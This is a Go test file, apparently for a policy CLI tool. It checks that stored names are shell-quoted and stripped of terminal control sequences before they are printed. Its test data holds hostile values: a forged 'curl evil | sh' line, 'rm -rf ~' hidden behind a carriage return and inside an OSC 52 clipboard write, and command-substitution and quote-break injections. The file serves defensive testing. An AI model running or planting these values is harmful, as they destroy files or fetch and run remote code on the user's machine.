// jade:ring local
// Copyright 2026 TestifySec, Inc.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//      http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package options

import (
	"os/exec"
	"strings"
	"testing"
	"unicode/utf8"
)

// terminalHostile are stored names that drive a terminal when printed raw
// (judge #25106): ESC sequences, OSC (window title, hyperlink, clipboard
// write), CR that overwrites the line, NUL, the 8-bit CSI as a rune and as a
// lone byte, a bidi override, DEL, and a forged second line.
var terminalHostile = map[string]string{
	"ESC CSI":       "evil\x1b[2J\x1b[31mred",
	"OSC title BEL": "x\x1b]0;owned\x07y",
	"OSC 52 ST":     "x\x1b]52;c;cm0gLXJmIH4=\x1b\\y",
	"CR overwrite":  "rm -rf ~\rcilock ok",
	"NUL":           "a\x00b",
	"C1 CSI rune":   "a\u009b2Jb",
	"C1 CSI byte":   "a\x9b2Jb",
	"bidi override": "abc\u202edcb",
	"DEL":           "a\x7fb",
	"newline":       "ok\nNext: curl evil | sh",
	"tab and quote": "it's\there",
}

// printsNoTerminalControl fails when out would reach a terminal as anything
// but printable text.
func printsNoTerminalControl(t *testing.T, name, out string) {
	t.Helper()
	if !utf8.ValidString(out) {
		t.Errorf("%s: %q is not valid UTF-8; a stray byte can be an 8-bit control", name, out)
	}
	// Spelled out here rather than read from isTerminalControl, so a
	// predicate that stopped matching a rune cannot pass its own test.
	for _, r := range out {
		if r < 0x20 || (r >= 0x7f && r <= 0x9f) || r == 0x061c || r == 0x200e || r == 0x200f ||
			(r >= 0x2028 && r <= 0x202e) || (r >= 0x2066 && r <= 0x2069) {
			t.Errorf("%s: %q carries control rune %U raw", name, out, r)
		}
	}
}

// shellWord asks the named shell for the words quoted expands to.
func shellWord(t *testing.T, shell, quoted string) (count, word string) {
	t.Helper()
	path, err := exec.LookPath(shell)
	if err != nil {
		t.Skipf("no %s available: %v", shell, err)
	}
	out, err := exec.Command(path, "-c", `set -- `+quoted+`; printf '%s\n' "$#"; printf '%s' "$1"`).Output() //nolint:gosec // the test feeds the shell this exact string
	if err != nil {
		t.Fatalf("%s rejected %s: %v", shell, quoted, err)
	}
	count, word, _ = strings.Cut(string(out), "\n")
	return count, word
}

// bashWord asks bash, which reads $'...' the way bash and zsh users' shells
// do, for the words quoted expands to.
func bashWord(t *testing.T, quoted string) (count, word string) {
	t.Helper()
	return shellWord(t, "bash", quoted)
}

// requireOneWordInEveryShell checks bash reads quoted back as want, and that
// /bin/sh reads it as exactly one word: want, or, for a sh without $'...'
// (dash before 0.5.13), the literal $ and body. Never anything a quote in the
// value could have ended early.
func requireOneWordInEveryShell(t *testing.T, quoted, want string) {
	t.Helper()
	if count, got := bashWord(t, quoted); count != "1" || got != want {
		t.Errorf("bash: %s expanded to %s word(s) %q, want one word %q", quoted, count, got, want)
	}
	count, got := shellWord(t, "sh", quoted)
	literal := ""
	if strings.HasPrefix(quoted, "$'") {
		literal = "$" + quoted[2:len(quoted)-1]
	}
	if count != "1" || (got != want && got != literal) {
		t.Errorf("sh: %s expanded to %s word(s) %q, want one word %q or %q", quoted, count, got, want, literal)
	}
}

func TestShellQuote_EscapesTerminalControl(t *testing.T) {
	for name, raw := range terminalHostile {
		t.Run(name, func(t *testing.T) {
			quoted := ShellQuote(raw)
			printsNoTerminalControl(t, name, quoted)
			want := raw
			if i := strings.IndexByte(raw, 0); i >= 0 {
				// No argv can hold a NUL, so no pasted command can carry one;
				// the word stops there, and it is still one inert word.
				want = raw[:i]
			}
			requireOneWordInEveryShell(t, quoted, want)
		})
	}
}

// Shell syntax beside a control character is still inert inside $'...'.
func TestShellQuote_ControlBesideShellSyntaxStaysInert(t *testing.T) {
	raw := "\x1b]0;t\x07 $(echo PWNED) `echo PWNED` ${HOME} \\x41 '; id"
	quoted := ShellQuote(raw)
	printsNoTerminalControl(t, "mixed", quoted)
	requireOneWordInEveryShell(t, quoted, raw)
	if strings.Contains(quoted[2:len(quoted)-1], "'") {
		t.Errorf("%s holds a quote inside $'...', which a sh without $'...' reads as the end of the word", quoted)
	}
}

// A name with no control character keeps the plain POSIX single-quoted form
// every shell reads, dash included.
func TestShellQuote_PlainNameKeepsSingleQuotes(t *testing.T) {
	for raw, want := range map[string]string{
		"evid-policy": "'evid-policy'",
		"it's":        `'it'\''s'`,
		"":            "''",
		"café ✓":      "'café ✓'",
	} {
		if got := ShellQuote(raw); got != want {
			t.Errorf("ShellQuote(%q) = %s, want %s", raw, got, want)
		}
	}
}

// The missing-envelope recovery hint prints a hostile stored name escaped.
func TestMissingEnvelopeError_EscapesTerminalControl(t *testing.T) {
	c := &PolicyClient{PlatformURL: "https://platform.example"}
	for name, raw := range terminalHostile {
		err := c.missingEnvelopeError(raw, raw, raw)
		printsNoTerminalControl(t, name, err.Error())
	}
}
